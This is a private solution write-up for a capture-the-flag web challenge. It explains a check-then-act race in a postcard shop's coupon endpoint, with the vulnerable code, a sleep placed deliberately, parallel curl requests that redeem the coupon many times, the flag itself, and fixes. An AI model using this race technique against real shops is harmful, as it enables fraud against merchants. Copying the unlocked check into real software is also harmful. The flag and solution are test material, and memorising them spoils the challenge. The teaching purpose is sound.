# Challenge 3 — Last Call (Solution, private)

**Category:** Web · **Difficulty:** Hard
**Flag:** `Securinets{s1d1_b0u_s41d_f0r_fr33}`

## The shop

The traveller wants the **Sidi Bou Saïd** postcard — the most expensive one at
**150 credits**. You start with **0 credits**. A launch coupon (`LAUNCH100`)
grants **+100 credits**, "one per customer."

Honest maths: one coupon = 100 credits < 150. You can't afford Sidi Bou Saïd…
by playing fair.

## The bug (TOCTOU race condition)

`/redeem` does a classic check-then-act with no lock:

```python
if session['coupon_used']:      # check
    return "already used"
time.sleep(...)                 # DB round-trip window
session['credits'] += 100       # act
session['coupon_used'] = True
```

If you fire many `/redeem` requests **concurrently**, they all pass the
`coupon_used` check before any of them sets it to `True`. Each one adds 100
credits. Two or more wins → ≥ 200 credits → you can buy the 150-credit card.

## Exploit

1. Load `/shop` once to get a session cookie.
2. Send ~20 `POST /redeem` **in parallel**, reusing the same cookie.
3. `POST /buy {"id":"sidi-bou-said"}` — the flag is in the response.

```bash
python solve.py http://<host>:<port>
```

Expected:
```
[*] coupon applied N time(s) across 20 parallel requests
[+] The traveller finally gets their Sidi Bou Saïd postcard! Securinets{...}
```

curl version:
```bash
# grab a cookie
curl -s -c jar http://<host>:<port>/shop >/dev/null
# hammer redeem in parallel
for i in $(seq 20); do curl -s -b jar -X POST http://<host>:<port>/redeem & done; wait
# buy the card
curl -s -b jar -X POST http://<host>:<port>/buy \
     -H 'Content-Type: application/json' -d '{"id":"sidi-bou-said"}'
```

## Teaching point

"One per customer" enforced with a non-atomic check is a TOCTOU bug. Fixes:
a per-session lock around check-and-update, an atomic DB update
(`UPDATE ... WHERE coupon_used = false` and check affected rows), or idempotency
keys. Never gate a limited resource on a read you act on later.

## Note for organizers

- Flag is read from `RCTF_FLAG` → dynamic (`tail`) flags work.
- State is per-session **in process memory**, so the container MUST run a single
  gunicorn worker (`--workers 1 --threads 16`). Multiple workers would shard the
  wallet across processes and hide the bug. This is set in the Dockerfile.
- The 0.15s sleep in `/redeem` widens the window so the race is reliably
  winnable; remove/shrink it if you want to make the challenge harder.
